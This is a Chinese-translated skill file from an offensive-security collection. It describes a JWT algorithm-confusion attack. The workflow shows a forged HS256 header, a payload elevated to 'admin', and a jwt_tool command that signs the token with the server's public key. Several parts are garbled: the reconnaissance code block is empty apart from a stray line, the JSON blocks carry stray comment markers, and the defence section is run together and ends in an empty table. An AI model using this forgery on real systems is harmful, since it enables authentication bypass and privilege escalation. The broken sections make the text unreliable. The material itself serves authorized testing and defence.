---
name: jwt-algorithm-confusion
title: JWT 算法混淆
description: 识别并利用 JSON Web Token（JWT）中的算法混淆漏洞。本技能详细说明如何通过将签名算法从非对称（RS256）改为对称（HS256），并把公钥当作对称密钥使用，从而绕过签名校验。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [jwt, api-security, logic-flaws, authentication, cryptography, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/apis/jwt-algorithm-confusion/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# JWT 算法混淆

## 使用场景
- 在测试使用 JWT 进行会话管理或身份认证的 API 或 Web 应用时。
- 当应用使用非对称签名算法（如 RS256）且能够获取到应用公钥时，尝试伪造任意 JWT（例如提权为 'admin'）。


## 前置条件
- 漏洞赏金项目提供的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：侦察（寻找公钥）

```text
# Concept: JWT Algorithm Confusion ```

### 阶段 2：拦截并修改 JWT 头部

```json
// {
  "alg": "HS256",
  "typ": "JWT"
}
```

### 阶段 3：修改载荷（提权）

```json
// {
  "user": "attacker",
  "role": "admin",
  "iat": 1716260400
}
```

### 阶段 4：对伪造的 JWT 进行签名

```bash
# jwt_tool.py [ENCODED_HEADER].[ENCODED_PAYLOAD] -S hs256 -k public_key.pem
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Forge JWT ] --> B{Server Accepts? ]}
    B -->|Yes| C[Exploit API ]
    B -->|No| D[Check None Alg ]
    C --> E[Document Flaw ]
```


## 🔵 蓝队检测与防御
- **强制算法校验**：**库更新**：**公钥保密（对称回退场景）**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
JWT 算法混淆 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[JWT 算法混淆](https://portswigger.net/web-security/jwt/algorithm-confusion)
- Auth0：[JSON Web Token 库中的严重漏洞](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/apis/jwt-algorithm-confusion/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
